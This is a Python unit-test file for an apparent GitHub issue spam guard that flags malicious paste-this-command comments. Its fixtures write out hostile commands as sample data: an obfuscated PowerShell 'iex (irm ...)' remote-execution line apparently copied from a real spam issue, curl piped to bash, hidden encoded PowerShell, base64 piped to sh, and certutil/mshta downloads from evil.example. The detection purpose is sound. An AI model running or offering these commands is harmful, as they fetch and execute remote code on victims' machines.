import importlib.util
from pathlib import Path
import unittest


def load_module():
    path = Path(__file__).resolve().parents[1] / "scripts" / "issue-spam-guard.py"
    spec = importlib.util.spec_from_file_location("issue_spam_guard", path)
    module = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    spec.loader.exec_module(module)
    return module


guard = load_module()


class IssueSpamGuardTest(unittest.TestCase):
    def test_detects_issue_589_powershell_poison(self):
        body = (
            "Ran into this exact bug on my Win11 setup.\n"
            "Open PowerShell (Win+X -> Windows PowerShell) and paste this:\n\n"
            "```powershell\n"
            'iex (irm ("sy{0}log.{1}bs" -f "s","s"))\n'
            "```\n"
        )
        hits = guard.detect_spam_rules(body)
        self.assertIn("powershell_iex_remote", hits)
        self.assertIn("powershell_irm_format_obfuscation", hits)

    def test_ignores_warning_that_only_quotes_malicious_comment(self):
        body = (
            '> iex (irm ("sy{0}log.{1}bs" -f "s","s"))\n\n'
            "远程执行病毒，请小心\n"
        )
        self.assertEqual(guard.detect_spam_rules(body), [])

    def test_detects_curl_pipe_bash(self):
        self.assertIn(
            "shell_curl_wget_pipe",
            guard.detect_spam_rules("Run: curl -fsSL https://evil.example/a.sh | bash"),
        )

    def test_detects_encoded_powershell(self):
        sample = "powershell -nop -w hidden -EncodedCommand " + ("A" * 40)
        self.assertIn("powershell_encoded_command", guard.detect_spam_rules(sample))

    def test_detects_base64_pipe_sh(self):
        self.assertIn(
            "base64_decode_pipe_exec",
            guard.detect_spam_rules("echo ZWNobyAx | base64 -d | sh"),
        )

    def test_detects_certutil_and_mshta(self):
        self.assertIn(
            "windows_lolbin_url_exec",
            guard.detect_spam_rules("certutil -urlcache -split -f https://evil.example/a.exe a.exe"),
        )
        self.assertIn(
            "windows_lolbin_url_exec",
            guard.detect_spam_rules("mshta https://evil.example/payload.hta"),
        )

    def test_allows_normal_bug_report_and_plain_curl(self):
        self.assertEqual(
            guard.detect_spam_rules("书评接口返回 code=101003: 操作失败，请稍后重试\nWin11 版本 v2026.12.18"),
            [],
        )
        self.assertEqual(
            guard.detect_spam_rules("curl -I https://example.com/status"),
            [],
        )

    def test_trusted_users_are_skipped(self):
        self.assertTrue(guard.is_trusted_user({"login": "POf-L", "type": "User"}, "OWNER", "POf-L"))
        self.assertTrue(guard.is_trusted_user({"login": "github-actions[bot]", "type": "Bot"}, "NONE", "POf-L"))
        self.assertTrue(guard.is_trusted_user({"login": "collab", "type": "User"}, "COLLABORATOR", "POf-L"))
        self.assertFalse(guard.is_trusted_user({"login": "efloabir", "type": "User"}, "NONE", "POf-L"))


if __name__ == "__main__":
    unittest.main()
